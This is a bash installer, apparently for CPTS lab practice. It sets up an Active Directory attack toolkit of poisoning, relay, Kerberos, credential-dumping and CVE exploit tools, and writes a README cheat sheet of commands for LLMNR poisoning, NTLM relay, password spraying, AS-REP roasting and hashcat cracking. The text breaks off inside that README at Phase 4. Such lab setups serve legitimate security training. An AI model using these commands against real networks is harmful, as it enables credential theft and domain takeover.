#!/bin/bash
# ===========================================================================
#   AD Attack Toolkit — Automated Setup for CPTS / Red Team Labs
#   Organizes tools by attack phase following HTB CPTS module order
#
#   Tested on : Kali Linux 2024+, Parrot OS Security 6+
#   Usage     : bash setup.sh [--no-move]
#   Options   :
#     --no-move   Skip Step 2 (don't look for pre-existing tools in $HOME).
#                 Use this on a fresh machine.
#
#   What it does:
#     1. Creates a Python venv at ~/AD-Attack/.venv (avoids system conflicts)
#     2. Creates phase-based directory structure under ~/AD-Attack/
#     3. Installs tools per phase (pip/gem/apt/git/wget)
#     4. Symlinks Impacket scripts into the right phase folders
#     5. Generates README.md with quick-reference commands
#     6. Generates check_tools.sh for verifying the install
#
#   Known conflicts handled automatically:
#     - coercer vs impacket version conflict → coercer uses pipx (isolated venv)
#     - MAN-SPIDER correct PyPI name (not 'manspider')
#     - ntlmrelayx.py symlinked into BOTH 02/ and 08/
#     - All /usr/local/bin symlinks use sudo
#
#   Loot directory (.gitignore'd automatically — never committed):
#     loot/hashes/    → NTLMv2 captures, Kerberoast/ASREPRoast hashes
#     loot/tickets/   → .ccache / .kirbi files
#     loot/creds/     → cleartext / DPAPI secrets
#     loot/files/     → Snaffler / manspider file finds
#     loot/bloodhound/ → BloodHound JSON/ZIP output
#
#   Author  : Kevin (CPTS Lab)
#   License : MIT
# ===========================================================================

set -euo pipefail

# ── Colors ──────────────────────────────────────────────────────────────────
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; CYAN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'

log_ok()   { echo -e "${GREEN}[+]${NC} $1"; }
log_info() { echo -e "${BLUE}[*]${NC} $1"; }
log_warn() { echo -e "${YELLOW}[!]${NC} $1"; }
log_err()  { echo -e "${RED}[-]${NC} $1"; }
section()  {
    echo -e "\n${BOLD}${CYAN}══════════════════════════════════════════════════════${NC}"
    echo -e "${BOLD}${CYAN}  $1${NC}"
    echo -e "${BOLD}${CYAN}══════════════════════════════════════════════════════${NC}"
}

# ── Config ───────────────────────────────────────────────────────────────────
AD="$HOME/AD-Attack"
VENV="$AD/.venv"
VPIP="$VENV/bin/pip"
VPYTHON="$VENV/bin/python3"
SKIP_MOVE=false
[[ "${1:-}" == "--no-move" ]] && SKIP_MOVE=true

# ── Prereq check ─────────────────────────────────────────────────────────────
section "PREREQ CHECK"

MISSING_PREREQS=()
for req in git wget python3 pip3 gem sudo; do
    command -v "$req" &>/dev/null || MISSING_PREREQS+=("$req")
done

if [[ ${#MISSING_PREREQS[@]} -gt 0 ]]; then
    log_err "Missing prerequisites: ${MISSING_PREREQS[*]}"
    log_info "Fix with: sudo apt-get install -y git wget python3 python3-pip ruby-rubygems"
    exit 1
fi

# Check python3-venv
python3 -m venv --help &>/dev/null 2>&1 || {
    log_info "Installing python3-venv..."
    sudo apt-get install -y python3-venv -qq
}

log_ok "All prerequisites satisfied."

# ===========================================================================
# STEP 0 — Python venv (shared, avoids system package conflicts)
# ===========================================================================
section "STEP 0 — Python venv"

mkdir -p "$AD"

if [[ ! -d "$VENV" ]]; then
    log_info "Creating venv at $VENV ..."
    python3 -m venv "$VENV" \
        && log_ok "venv created" \
        || { log_err "venv creation failed — check python3-venv"; exit 1; }
else
    log_warn "venv already exists, skipping."
fi

# Upgrade pip inside venv silently
"$VPIP" install --upgrade pip -q

# Add commented activate hint to .bashrc (user opts in)
ACTIVATE_LINE="source $VENV/bin/activate  # AD-Attack venv"
if ! grep -qF "AD-Attack venv" "$HOME/.bashrc" 2>/dev/null; then
    printf '\n# AD-Attack venv — uncomment to auto-activate\n# %s\n' \
        "$ACTIVATE_LINE" >> "$HOME/.bashrc"
    log_ok "Activate hint added to ~/.bashrc (commented — remove # to auto-load)"
fi

log_info "To activate: source $VENV/bin/activate"

# ===========================================================================
# STEP 1 — Directory structure (phase-based, follows CPTS attack order)
# ===========================================================================
section "STEP 1 — Directory structure"

DIRS=(
    "$AD/00_setup"                  # scope.md, target notes, IP lists
    "$AD/01_initial_recon"          # unauthenticated enumeration
    "$AD/02_llmnr_poisoning"        # LLMNR/NBT-NS poisoning, NTLM relay
    "$AD/03_password_attacks"       # spraying, brute-force, AS-REP roasting
    "$AD/04_auth_enumeration"       # BloodHound, PowerView, LDAP
    "$AD/05_kerberos_attacks"       # Kerberoasting, delegation, SPN abuse
    "$AD/06_acl_privesc"            # ACL abuse, Shadow Credentials, DACL
    "$AD/07_lateral_movement"       # PTH, WinRM, LSASS, DPAPI
    "$AD/08_domain_compromise"      # DCSync, Golden Ticket, noPac, relay
    "$AD/09_bleeding_edge_cves"     # PrintNightmare, PetitPotam, Coercer
    "$AD/10_trust_attacks"          # child→parent, ExtraSids, cross-forest
    "$AD/11_adcs_attacks"           # ESC1–ESC8, certipy, PKINITtools
    "$AD/loot/hashes"               # NTLMv2, Kerberoast, ASREPRoast hashes
    "$AD/loot/tickets"              # .ccache / .kirbi Kerberos tickets
    "$AD/loot/creds"                # cleartext passwords, DPAPI secrets
    "$AD/loot/files"                # Snaffler / manspider sensitive file finds
    "$AD/loot/bloodhound"           # BloodHound JSON/ZIP output
    "$AD/wordlists"                 # rockyou, custom wordlists
    "$AD/reports"                   # pentest report drafts
)

for d in "${DIRS[@]}"; do
    mkdir -p "$d"
    log_ok "mkdir: $d"
done

# Scope template — fill in at engagement start
if [[ ! -f "$AD/00_setup/scope.md" ]]; then
    cat > "$AD/00_setup/scope.md" << 'SCOPE'
# Engagement Scope

## Target Environment
- Domain      :
- DC IP       :
- DC Hostname :
- Subnet      :
- DNS Server  :

## Credentials (in scope)
| Username | Password / Hash | Privilege | Source |
|----------|-----------------|-----------|--------|
|          |                 |           |        |

## Notes

SCOPE
    log_ok "scope.md template created → $AD/00_setup/scope.md"
fi

# ===========================================================================
# STEP 2 — Move pre-existing tools from $HOME (skip with --no-move)
# ===========================================================================
section "STEP 2 — Move existing tools"

move_tool() {
    # $1 = tool name (relative to $HOME), $2 = destination directory
    local src="$HOME/$1"
    local dst="$2"
    if [[ -e "$src" ]]; then
        mv "$src" "$dst/" 2>/dev/null \
            && log_ok "Moved: $1 → $dst" \
            || log_warn "Could not move $1 (permission denied?)"
    else
        log_warn "Not found, skipping: $src"
    fi
}

if $SKIP_MOVE; then
    log_info "--no-move flag set — skipping tool relocation."
else
    log_info "Looking for pre-existing tools in \$HOME..."
    move_tool "enum4linux-ng"   "$AD/01_initial_recon"
    move_tool "o365spray"       "$AD/03_password_attacks"
    move_tool "impacket"        "$AD/04_auth_enumeration"
    move_tool "windapsearch"    "$AD/04_auth_enumeration"
    move_tool "Rubeus"          "$AD/05_kerberos_attacks"
    move_tool "mimikatz_bin"    "$AD/07_lateral_movement"
    move_tool "laZagne"         "$AD/07_lateral_movement"
    move_tool "LaZagne"         "$AD/07_lateral_movement"
    move_tool "noPac"           "$AD/08_domain_compromise"
    move_tool "PKINITtools"     "$AD/08_domain_compromise"
    move_tool "krbrelayx"       "$AD/08_domain_compromise"
    move_tool "wordlist"        "$AD/wordlists"
    log_ok "Tool relocation complete."
fi

# ===========================================================================
# STEP 3 — Install tools by phase
# ===========================================================================
section "STEP 3 — Install tools"

# ── Helper functions ─────────────────────────────────────────────────────────

# Install into the shared venv (preferred — avoids system conflicts)
venv_pip() {
    # $1 = PyPI package name, $2 = display name
    log_info "venv pip: $2"
    "$VPIP" install "$1" -q \
        && log_ok "$2 installed (venv)" \
        || log_warn "$2 install failed in venv"
}

# Install system-wide (for tools that must be on PATH without venv activation)
sys_pip() {
    # $1 = PyPI package name, $2 = display name
    log_info "sys pip: $2"
    pip3 install "$1" -q --break-system-packages 2>/dev/null \
        && log_ok "$2 installed (system)" \
        || log_warn "$2 system pip failed"
}

# Install a Ruby gem
install_gem() {
    log_info "gem: $1"
    gem install "$1" -q 2>/dev/null \
        && log_ok "$1 installed (gem)" \
        || log_warn "$1 gem install failed"
}

# Git clone (only if destination doesn't already exist / is empty)
clone_if_missing() {
    # $1 = destination path, $2 = git URL, $3 = display name
    if [[ ! -d "$1" ]] || [[ -z "$(ls -A "$1" 2>/dev/null)" ]]; then
        log_info "Cloning $3..."
        git clone --depth 1 "$2" "$1" -q \
            && log_ok "$3 → $1" \
            || log_err "$3 clone failed"
    else
        log_warn "$3 already exists, skipping."
    fi
}

# Download a binary and make it executable
download_bin() {
    # $1 = URL, $2 = output path, $3 = display name
    log_info "Downloading: $3"
    wget -q "$1" -O "$2" \
        && chmod +x "$2" \
        && log_ok "$3 → $2" \
        || log_err "$3 download failed"
}

# Create /usr/local/bin symlink (requires sudo)
make_symlink() {
    # $1 = source path, $2 = link name in /usr/local/bin
    if [[ -f "$1" ]]; then
        sudo ln -sf "$1" "/usr/local/bin/$2" \
            && log_ok "Symlink: $2 → /usr/local/bin" \
            || log_warn "Symlink failed: $2 (try running with sudo)"
    else
        log_warn "Source not found for symlink: $1"
    fi
}

# ── PHASE 1: Initial Recon ───────────────────────────────────────────────────
log_info "[Phase 1] Initial recon..."

# System packages
for pkg in ldap-utils smbclient smbmap; do
    if ! dpkg -s "$pkg" &>/dev/null; then
        sudo apt-get install -y "$pkg" -qq 2>/dev/null \
            && log_ok "apt: $pkg" \
            || log_warn "apt $pkg failed"
    else
        log_warn "apt: $pkg already installed."
    fi
done

# enum4linux-ng
clone_if_missing \
    "$AD/01_initial_recon/enum4linux-ng" \
    "https://github.com/cddmp/enum4linux-ng.git" \
    "enum4linux-ng"

# adidnsdump — DNS zone dump via LDAP (no privs needed on old DCs)
venv_pip "adidnsdump" "adidnsdump"

# MAN-SPIDER — SMB crawler for sensitive files (correct PyPI name: MAN-SPIDER)
# Note: PyPI package is 'MAN-SPIDER', NOT 'manspider'
if ! "$VPYTHON" -c "import manspider" 2>/dev/null; then
    log_info "venv pip: MAN-SPIDER (SMB spider)"
    "$VPIP" install MAN-SPIDER -q \
        && log_ok "MAN-SPIDER installed (venv)" \
        || {
            log_warn "PyPI failed — cloning from source..."
            clone_if_missing \
                "$AD/01_initial_recon/MANSPIDER" \
                "https://github.com/blacklanternsecurity/MANSPIDER.git" \
                "MANSPIDER"
            [[ -f "$AD/01_initial_recon/MANSPIDER/requirements.txt" ]] && \
                "$VPIP" install -r "$AD/01_initial_recon/MANSPIDER/requirements.txt" -q \
                && log_ok "MAN-SPIDER installed from source"
        }
else
    log_warn "manspider already in venv."
fi

# ── PHASE 2: LLMNR / NTLM Relay ─────────────────────────────────────────────
log_info "[Phase 2] LLMNR poisoning & NTLM relay..."

clone_if_missing \
    "$AD/02_llmnr_poisoning/Responder" \
    "https://github.com/lgandx/Responder.git" \
    "Responder"

# Inveigh — PowerShell alternative for Windows targets
clone_if_missing \
    "$AD/02_llmnr_poisoning/Inveigh" \
    "https://github.com/Kevin-Robertson/Inveigh.git" \
    "Inveigh"

# mitm6 — IPv6 MITM for WPAD/NTLM relay attacks
if ! command -v mitm6 &>/dev/null; then
    venv_pip "mitm6" "mitm6"
    make_symlink "$VENV/bin/mitm6" "mitm6"
else
    log_warn "mitm6 already installed."
fi

# ntlmrelayx.py symlink: created in Step 4 after impacket is confirmed

# ── PHASE 3: Password Attacks ────────────────────────────────────────────────
log_info "[Phase 3] Password attacks..."

# Kerbrute — fast Kerberos username enum / password spray
KERBRUTE_BIN="$AD/03_password_attacks/kerbrute"
if [[ ! -f "$KERBRUTE_BIN" ]]; then
    download_bin \
        "https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute_linux_amd64" \
        "$KERBRUTE_BIN" "kerbrute"
else
    log_warn "kerbrute already exists."
fi

# DomainPasswordSpray — PowerShell spray (run from Windows target)
clone_if_missing \
    "$AD/03_password_attacks/DomainPasswordSpray" \
    "https://github.com/dafthack/DomainPasswordSpray.git" \
    "DomainPasswordSpray"

# NetExec (successor to CrackMapExec)
if ! command -v netexec &>/dev/null && ! command -v nxc &>/dev/null; then
    log_info "Installing NetExec..."
    "$VPIP" install netexec -q \
        && make_symlink "$VENV/bin/nxc" "nxc" \
        && make_symlink "$VENV/bin/netexec" "netexec" \
        && log_ok "NetExec installed + symlinked" \
        || {
            log_warn "venv install failed, trying pipx..."
            command -v pipx &>/dev/null || sudo apt-get install -y pipx -qq
            pipx install netexec 2>/dev/null \
                && log_ok "NetExec via pipx" \
                || log_err "NetExec install failed — see: https://github.com/Pennyw0rth/NetExec"
        }
else
    log_warn "NetExec/nxc already installed."
fi

# Hashcat
if ! command -v hashcat &>/dev/null; then
    sudo apt-get install -y hashcat -qq && log_ok "hashcat installed"
else
    log_warn "hashcat already installed."
fi

# ── PHASE 4: Authenticated Enumeration ───────────────────────────────────────
log_info "[Phase 4] Authenticated enumeration..."

# BloodHound.py — cross-platform ingestor
clone_if_missing \
    "$AD/04_auth_enumeration/BloodHound.py" \
    "https://github.com/dirkjanm/BloodHound.py.git" \
    "BloodHound.py"

venv_pip "bloodhound"     "bloodhound (BloodHound.py deps)"
venv_pip "ldapdomaindump" "ldapdomaindump"

# PowerView.ps1 — run from Windows target (upload)
POWERVIEW_PATH="$AD/04_auth_enumeration/PowerView.ps1"
if [[ ! -f "$POWERVIEW_PATH" ]]; then
    wget -q \
        "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1" \
        -O "$POWERVIEW_PATH" \
        && log_ok "PowerView.ps1 downloaded" \
        || log_warn "PowerView download failed"
else
    log_warn "PowerView.ps1 already exists."
fi

clone_if_missing \
    "$AD/04_auth_enumeration/windapsearch" \
    "https://github.com/ropnop/windapsearch.git" \
    "windapsearch"

clone_if_missing \
    "$AD/04_auth_enumeration/LAPSToolkit" \
    "https://github.com/leoloobeek/LAPSToolkit.git" \
    "LAPSToolkit"

# Impacket — core dependency (many tools depend on it)
# Installed into venv; scripts land in $VENV/bin/*.py
if ! "$VPYTHON" -c "import impacket" 2>/dev/null; then
    log_info "Installing impacket into venv..."
    if [[ -d "$AD/04_auth_enumeration/impacket" ]]; then
        # Use local editable install if moved from $HOME
        "$VPIP" install -e "$AD/04_auth_enumeration/impacket" -q \
            && log_ok "impacket installed (local editable)" \
            || log_warn "impacket local install failed, falling back to PyPI"
    fi
    # PyPI fallback
    "$VPYTHON" -c "import impacket" 2>/dev/null || \
        "$VPIP" install impacket -q \
        && log_ok "impacket installed (PyPI)"
else
    log_warn "impacket already in venv."
fi

# ── PHASE 5: Kerberos Attacks ────────────────────────────────────────────────
log_info "[Phase 5] Kerberos attacks..."
# GetUserSPNs.py, GetNPUsers.py, getST.py, ticketer.py → impacket (venv)
# Rubeus.exe → upload to Windows target (moved in Step 2 if pre-existing)
log_ok "Kerberos tools ready (Impacket in venv; Rubeus moved if pre-existing)"

# ── PHASE 6: ACL / PrivEsc ───────────────────────────────────────────────────
log_info "[Phase 6] ACL / Privilege escalation..."

# SharpView — C# PowerView port (upload to Windows target)
SHARPVIEW_PATH="$AD/06_acl_privesc/SharpView.exe"
if [[ ! -f "$SHARPVIEW_PATH" ]]; then
    wget -q \
        "https://github.com/dmchell/SharpView/releases/latest/download/SharpView.exe" \
        -O "$SHARPVIEW_PATH" 2>/dev/null \
        && log_ok "SharpView.exe downloaded" \
        || log_warn "SharpView download failed — get from: https://github.com/dmchell/SharpView"
fi

# pywhisker — Shadow Credentials attack from Linux
clone_if_missing \
    "$AD/06_acl_privesc/pywhisker" \
    "https://github.com/ShutdownRepo/pywhisker.git" \
    "pywhisker"

if [[ -f "$AD/06_acl_privesc/pywhisker/requirements.txt" ]]; then
    "$VPIP" install -r "$AD/06_acl_privesc/pywhisker/requirements.txt" -q \
        && log_ok "pywhisker deps installed"
fi

# dacledit.py symlink → created in Step 4 (lives in impacket venv)

# ── PHASE 7: Lateral Movement & Credential Access ─────────────────────────────
log_info "[Phase 7] Lateral movement & credential access..."

# evil-winrm
if ! command -v evil-winrm &>/dev/null; then
    install_gem "evil-winrm"
else
    log_warn "evil-winrm already installed."
fi

# smbmap (system — commonly used standalone)
if ! command -v smbmap &>/dev/null; then
    sys_pip "smbmap" "smbmap"
fi

# CrackMapExec (legacy — many tutorials still reference 'cme')
if ! command -v cme &>/dev/null; then
    sys_pip "crackmapexec" "CrackMapExec (legacy)" 2>/dev/null \
        || log_warn "CrackMapExec install failed (fine if NetExec is installed)"
fi

# pypykatz — pure-Python mimikatz, parse dumps from Linux
if ! "$VPYTHON" -c "import pypykatz" 2>/dev/null; then
    venv_pip "pypykatz" "pypykatz"
    make_symlink "$VENV/bin/pypykatz" "pypykatz"
else
    log_warn "pypykatz already in venv."
fi

# lsassy — remote LSASS dump via SMB + parser
if ! command -v lsassy &>/dev/null; then
    venv_pip "lsassy" "lsassy"
    make_symlink "$VENV/bin/lsassy" "lsassy"
else
    log_warn "lsassy already installed."
fi

# DonPAPI — DPAPI secrets: browser creds, wifi, DPAPI blobs
clone_if_missing \
    "$AD/07_lateral_movement/DonPAPI" \
    "https://github.com/login-securite/DonPAPI.git" \
    "DonPAPI"

if [[ -f "$AD/07_lateral_movement/DonPAPI/requirements.txt" ]]; then
    "$VPIP" install -r "$AD/07_lateral_movement/DonPAPI/requirements.txt" -q \
        && log_ok "DonPAPI deps installed"
fi

# Snaffler.exe — credential/config file hunter (upload to Windows target)
SNAFFLER_DIR="$AD/07_lateral_movement/Snaffler"
mkdir -p "$SNAFFLER_DIR"
if [[ ! -f "$SNAFFLER_DIR/Snaffler.exe" ]]; then
    wget -q \
        "https://github.com/SnaffCon/Snaffler/releases/latest/download/Snaffler.exe" \
        -O "$SNAFFLER_DIR/Snaffler.exe" 2>/dev/null \
        && log_ok "Snaffler.exe downloaded" \
        || log_warn "Snaffler download failed"
fi

# ── PHASE 8: Domain Compromise ───────────────────────────────────────────────
log_info "[Phase 8] Domain compromise..."
# secretsdump.py, psexec.py, ntlmrelayx.py → impacket (venv), symlinked in Step 4

# gpp-decrypt — decrypt MS14-025 GPP passwords
if ! command -v gpp-decrypt &>/dev/null; then
    sudo apt-get install -y gpp-decrypt -qq 2>/dev/null \
        && log_ok "gpp-decrypt installed" \
        || log_warn "gpp-decrypt apt failed"
fi

# noPac (CVE-2021-42278 + CVE-2021-42287 MachineAccountQuota abuse)
clone_if_missing \
    "$AD/08_domain_compromise/noPac" \
    "https://github.com/Ridter/noPac.git" \
    "noPac"

# PKINITtools — Kerberos PKINIT + Shadow Credentials chain
clone_if_missing \
    "$AD/08_domain_compromise/PKINITtools" \
    "https://github.com/dirkjanm/PKINITtools.git" \
    "PKINITtools"

if [[ -f "$AD/08_domain_compromise/PKINITtools/requirements.txt" ]]; then
    "$VPIP" install -r "$AD/08_domain_compromise/PKINITtools/requirements.txt" -q \
        && log_ok "PKINITtools deps installed"
fi

# ── PHASE 9: Bleeding Edge CVEs ──────────────────────────────────────────────
log_info "[Phase 9] Bleeding edge CVEs..."

clone_if_missing \
    "$AD/09_bleeding_edge_cves/PrintNightmare" \
    "https://github.com/cube0x0/CVE-2021-1675.git" \
    "PrintNightmare (CVE-2021-1675)"

clone_if_missing \
    "$AD/09_bleeding_edge_cves/PetitPotam" \
    "https://github.com/topotam/PetitPotam.git" \
    "PetitPotam (CVE-2021-36942)"

# Coercer — unified coercion framework (replaces/augments PetitPotam)
# IMPORTANT: Coercer requires impacket 0.10 but our venv uses 0.13+
# Solution: pipx gives coercer its own isolated venv → zero conflict
if ! command -v coercer &>/dev/null; then
    log_info "Installing Coercer via pipx (isolated venv — avoids impacket conflict)..."
    if ! command -v pipx &>/dev/null; then
        sudo apt-get install -y pipx -qq \
            || pip3 install pipx --break-system-packages -q
    fi
    pipx install coercer 2>/dev/null \
        && log_ok "coercer installed (pipx)" \
        || {
            log_warn "pipx install failed, trying with pinned impacket..."
            pipx install coercer --pip-args="impacket==0.10.0" 2>/dev/null \
                && log_ok "coercer installed (pipx + impacket 0.10)" \
                || {
                    log_err "coercer install failed — manual install:"
                    echo "  git clone https://github.com/p0dalirius/Coercer"
                    echo "  pip install -r Coercer/requirements.txt --break-system-packages"
                }
        }
else
    log_warn "coercer already installed."
fi

# ── PHASE 10: Trust Attacks ───────────────────────────────────────────────────
log_info "[Phase 10] Trust attacks..."
# raiseChild.py, lookupsid.py, ticketer.py → impacket (symlinked in Step 4)
log_ok "Trust tools ready (Impacket suite in venv)"

# ── PHASE 11: ADCS ───────────────────────────────────────────────────────────
log_info "[Phase 11] ADCS attacks..."

# Certipy — enumerate + exploit AD Certificate Services
if ! command -v certipy &>/dev/null && ! "$VPYTHON" -c "import certipy" 2>/dev/null; then
    venv_pip "certipy-ad" "Certipy"
    make_symlink "$VENV/bin/certipy" "certipy"
else
    log_warn "certipy already installed."
fi

# PKINITtools already cloned above (Phase 8) — symlinked in Step 4

# ===========================================================================
# STEP 4 — Symlinks: Impacket scripts → correct phase folders
# ===========================================================================
section "STEP 4 — Impacket symlinks"

# Determine where impacket scripts live (venv or local clone)
IMPACKET_EXAMPLES=""
if [[ -d "$AD/04_auth_enumeration/impacket/examples" ]]; then
    IMPACKET_EXAMPLES="$AD/04_auth_enumeration/impacket/examples"
elif [[ -d "$VENV/bin" ]]; then
    IMPACKET_EXAMPLES="$VENV/bin"
fi

if [[ -n "$IMPACKET_EXAMPLES" ]]; then
    # Map: script → destination phase directory
    # ntlmrelayx.py appears twice intentionally (Phase 2 AND Phase 8)
    declare -A TOOL_PHASES=(
        # Phase 2 — NTLM Relay
        ["ntlmrelayx.py"]="$AD/02_llmnr_poisoning"
        # Phase 5 — Kerberos
        ["GetUserSPNs.py"]="$AD/05_kerberos_attacks"
        ["GetNPUsers.py"]="$AD/05_kerberos_attacks"
        ["getST.py"]="$AD/05_kerberos_attacks"
        ["ticketer.py"]="$AD/05_kerberos_attacks"
        # Phase 6 — ACL PrivEsc
        ["dacledit.py"]="$AD/06_acl_privesc"
        # Phase 7 — Lateral Movement
        ["psexec.py"]="$AD/07_lateral_movement"
        ["wmiexec.py"]="$AD/07_lateral_movement"
        ["smbserver.py"]="$AD/07_lateral_movement"
        ["smbclient.py"]="$AD/07_lateral_movement"
        # Phase 8 — Domain Compromise
        ["secretsdump.py"]="$AD/08_domain_compromise"
        ["rpcdump.py"]="$AD/08_domain_compromise"
        # Phase 10 — Trust Attacks
        ["raiseChild.py"]="$AD/10_trust_attacks"
        ["lookupsid.py"]="$AD/10_trust_attacks"
        ["ticketer.py"]="$AD/10_trust_attacks"
    )

    for tool in "${!TOOL_PHASES[@]}"; do
        phase="${TOOL_PHASES[$tool]}"
        src="$IMPACKET_EXAMPLES/$tool"
        if [[ -f "$src" ]]; then
            ln -sf "$src" "$phase/$tool" 2>/dev/null \
                && log_ok "Symlink: $tool → $phase/" \
                || log_warn "Symlink failed: $tool"
        else
            log_warn "Not found (skipped): $src"
        fi
    done

    # ntlmrelayx.py also needs to be in Phase 8 (duplicate symlink is intentional)
    NTLM_SRC="$IMPACKET_EXAMPLES/ntlmrelayx.py"
    [[ -f "$NTLM_SRC" ]] && \
        ln -sf "$NTLM_SRC" "$AD/08_domain_compromise/ntlmrelayx.py" 2>/dev/null && \
        log_ok "Symlink: ntlmrelayx.py → 08_domain_compromise/"

    # PKINITtools scripts → Phase 11 and Phase 6 (Shadow Credentials chain)
    for tool in gettgtpkinit.py getnthash.py; do
        PKINIT_SRC="$AD/08_domain_compromise/PKINITtools/$tool"
        if [[ -f "$PKINIT_SRC" ]]; then
            ln -sf "$PKINIT_SRC" "$AD/11_adcs_attacks/$tool" 2>/dev/null
            ln -sf "$PKINIT_SRC" "$AD/06_acl_privesc/$tool" 2>/dev/null
            log_ok "Symlink: $tool → 11_adcs_attacks/ + 06_acl_privesc/"
        fi
    done

    log_ok "Impacket symlinks done."
else
    log_warn "Impacket dir not found — symlinks skipped. Run after venv install."
fi

# PowerView.ps1 shared across multiple phases (reference — upload from any)
for phase in \
    "$AD/05_kerberos_attacks" \
    "$AD/06_acl_privesc" \
    "$AD/07_lateral_movement"
do
    ln -sf "$AD/04_auth_enumeration/PowerView.ps1" "$phase/PowerView.ps1" 2>/dev/null
done
log_ok "PowerView.ps1 symlinked into phases 05, 06, 07"

# ===========================================================================
# STEP 5 — .gitignore (loot and venv are NEVER committed)
# ===========================================================================
section "STEP 5 — .gitignore"

cat > "$AD/.gitignore" << 'EOF'
# Loot — contains sensitive credential data, NEVER commit
loot/

# Python venv
.venv/

# Kerberos artifacts
*.ccache
*.kirbi
*.pfx
*.dmp

# Common tool output
*.ntds
*.dit
EOF

cat > "$AD/loot/.gitignore" << 'EOF'
# Block everything in loot/ from being committed
*
!.gitignore
EOF

log_ok ".gitignore files created"

# ===========================================================================
# STEP 6 — README.md (quick-reference command cheatsheet)
# ===========================================================================
section "STEP 6 — README.md"

cat > "$AD/README.md" << 'READMEEOF'
# AD Attack Toolkit — CPTS Lab Environment

## Setup

```bash
# Activate venv before using Python tools
source ~/AD-Attack/.venv/bin/activate

# Verify all tools
bash ~/AD-Attack/check_tools.sh
```

## Directory Structure

```
00_setup/                → scope.md, target IPs, notes
01_initial_recon/        → enum4linux-ng, ldapsearch, smbmap, adidnsdump, manspider
02_llmnr_poisoning/      → Responder, mitm6, ntlmrelayx.py, Inveigh (upload to Windows)
03_password_attacks/     → kerbrute, nxc/NetExec, DomainPasswordSpray, hashcat
04_auth_enumeration/     → BloodHound.py, PowerView.ps1, windapsearch, ldapdomaindump, LAPSToolkit
05_kerberos_attacks/     → Rubeus (upload), GetUserSPNs.py, GetNPUsers.py, getST.py, ticketer.py
06_acl_privesc/          → pywhisker, dacledit.py, SharpView.exe (upload), PowerView.ps1
07_lateral_movement/     → evil-winrm, lsassy, pypykatz, DonPAPI, psexec.py, wmiexec.py, Snaffler.exe
08_domain_compromise/    → secretsdump.py, ntlmrelayx.py, noPac, PKINITtools, ticketer.py
09_bleeding_edge_cves/   → PrintNightmare, PetitPotam, Coercer
10_trust_attacks/        → raiseChild.py, lookupsid.py, ticketer.py
11_adcs_attacks/         → certipy, gettgtpkinit.py, getnthash.py

loot/hashes/             → NTLMv2 captures, Kerberoast / ASREPRoast hashes
loot/tickets/            → .ccache / .kirbi
loot/creds/              → cleartext / DPAPI secrets
loot/files/              → Snaffler / manspider finds
loot/bloodhound/         → BloodHound JSON/ZIP output
```

---

## Phase 1 — Unauthenticated Recon

```bash
# Nmap — identify AD ports
nmap -p 88,389,636,445,135,3268,3269 --open -sV \
    -oA ~/AD-Attack/00_setup/ad_ports <target_subnet>

# enum4linux-ng — SMB/RPC/LDAP unauthenticated
python3 ~/AD-Attack/01_initial_recon/enum4linux-ng/enum4linux-ng.py -A -C <DC_IP>

# ldapsearch — anonymous LDAP bind
ldapsearch -H ldap://<DC_IP> -x -b "DC=domain,DC=local" \
    | tee ~/AD-Attack/loot/ldap_anon.txt

# adidnsdump — DNS zone transfer via LDAP
source ~/AD-Attack/.venv/bin/activate
adidnsdump -u 'domain\user' -p 'pass' <DC_IP> --print-zones

# manspider — SMB spider for sensitive files (source venv first)
manspider <subnet>/24 -u user -p pass -d domain.local \
    -e xlsx csv txt xml ini conf config bat ps1 py \
    -c password cred secret token api key -t 10 \
    --out-dir ~/AD-Attack/loot/files/
```

---

## Phase 2 — LLMNR / NTLM Relay

```bash
# Responder — poison LLMNR/NBT-NS, capture NTLMv2 hashes
sudo python3 ~/AD-Attack/02_llmnr_poisoning/Responder/Responder.py \
    -I eth0 -wPv
# Hashes saved to: ~/AD-Attack/loot/hashes/

# mitm6 + ntlmrelayx — IPv6 MITM → NTLM relay to LDAP
# Terminal 1:
sudo mitm6 -d domain.local
# Terminal 2:
source ~/AD-Attack/.venv/bin/activate
sudo ntlmrelayx.py -6 -t ldaps://<DC_IP> --delegate-access --no-smb-server

# Relay to SMB (targets without signing)
sudo ntlmrelayx.py -tf ~/AD-Attack/00_setup/targets_nosigning.txt \
    -smb2support -i

# Crack captured NTLMv2
hashcat -m 5600 ~/AD-Attack/loot/hashes/ntlmv2.txt \
    ~/AD-Attack/wordlists/rockyou.txt
```

---

## Phase 3 — Password Attacks

```bash
# Kerbrute — Kerberos user enumeration
~/AD-Attack/03_password_attacks/kerbrute userenum \
    -d domain.local --dc <DC_IP> usernames.txt \
    --output ~/AD-Attack/loot/valid_users.txt

# Password spray (NetExec)
nxc smb <DC_IP> -u ~/AD-Attack/loot/valid_users.txt \
    -p 'Welcome1' --no-bruteforce --continue-on-success

# Spray with lockout protection (1 attempt per 30 min)
nxc smb <DC_IP> -u users.txt -p 'Welcome1' \
    --no-bruteforce --jitter 30 --delay 1800

# AS-REP Roasting (accounts with pre-auth disabled)
source ~/AD-Attack/.venv/bin/activate
GetNPUsers.py domain.local/ \
    -usersfile ~/AD-Attack/loot/valid_users.txt \
    -dc-ip <DC_IP> -format hashcat \
    | tee ~/AD-Attack/loot/hashes/asrep.txt

hashcat -m 18200 ~/AD-Attack/loot/hashes/asrep.txt \
    ~/AD-Attack/wordlists/rockyou.txt
```

---

## Phase 4 — Authenticated Enumeration

```bash
# BloodHound.py — collect all AD data
source ~/AD-Attack/.venv/bin/activate
python3 ~/AD-Attack/04_auth_enumeration/BloodHound.py/bloodhound.py \
    -d domain.local -u user -p pass \
    -dc dc.domain.local -c All --zip \
    --output ~/AD-Attack/loot/bloodhound/

# BloodHound CE GUI (Docker required)
docker run -p 8080:8080 specterops/bloodhound:latest
# Upload: ~/AD-Attack/loot/bloodhound/*.zip

# ldapdomaindump — HTML/JSON LDAP output
ldapdomaindump -u 'domain\user' -p 'pass' <DC_IP> \
    -o ~/AD-Attack/loot/ldapdump/

# windapsearch — privileged users / computers
python3 ~/AD-Attack/04_auth_enumeration/windapsearch/windapsearch.py \
    -d domain.local -u user -p pass --privileged-users

# LAPS passwords (PowerShell on Windows target)
Import-Module ~/AD-Attack/04_auth_enumeration/LAPSToolkit/LAPSToolkit.ps1
Get-LAPSComputers
